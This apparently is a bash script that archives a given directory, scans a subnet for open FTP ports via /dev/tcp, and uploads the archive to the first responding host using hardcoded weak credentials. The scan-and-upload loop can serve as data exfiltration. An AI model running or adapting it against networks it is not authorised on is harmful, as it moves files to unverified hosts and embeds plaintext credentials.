#!/bin/bash
set -euo pipefail
DIR="${1:-}";IP_ARG="${2:-}";MASK_ARG="${3:-}"
[[ -z "$DIR" || "$DIR" != /* || ! -d "$DIR" ]] && echo "Err dir" && exit 1
ip2int(){ local a b c d;IFS=. read -r a b c d<<<"$1";echo $(((a<<24)+(b<<16)+(c<<8)+d)); }
int2ip(){ local n=$1;echo "$(((n>>24)&255)).$(((n>>16)&255)).$(((n>>8)&255)).$((n&255))"; }
if [[ -n "$MASK_ARG" ]];then [[ "$MASK_ARG" == *.* ]] && MASK_INT=$(ip2int "$MASK_ARG") || MASK_INT=$(((0xFFFFFFFF<<(32-MASK_ARG))&0xFFFFFFFF));IP_INT=$(ip2int "$IP_ARG")
elif [[ "$IP_ARG" == */* ]];then IP_INT=$(ip2int "${IP_ARG%/*}");MASK_INT=$(((0xFFFFFFFF<<(32-${IP_ARG#*/}))&0xFFFFFFFF))
else echo "Err net" && exit 1;fi
NET_INT=$((IP_INT&MASK_INT));BCAST_INT=$((NET_INT|(~MASK_INT&0xFFFFFFFF)))
if ((BCAST_INT-NET_INT<=1));then START=$NET_INT;END=$BCAST_INT;else START=$((NET_INT+1));END=$((BCAST_INT-1));fi
BASE_DIR=$(basename "$DIR");PARENT_DIR=$(dirname "$DIR");ARCHIVE="/tmp/${BASE_DIR}_$(date +%Y%m%d_%H%M%S).tar.gz"
tar -czf "$ARCHIVE" -C "$PARENT_DIR" "$BASE_DIR"
for((ip=START;ip<=END;ip++));do
 TARGET_IP=$(int2ip "$ip")
 if timeout 0.5 bash -c "echo >/dev/tcp/$TARGET_IP/21" 2>/dev/null;then
  echo "Found FTP on $TARGET_IP"
  curl -s -T "$ARCHIVE" "ftp://$TARGET_IP/" --user "ftpuser:12345" && echo "Uploaded to $TARGET_IP" && rm -f "$ARCHIVE" && exit 0
 fi
done
rm -f "$ARCHIVE";exit 1
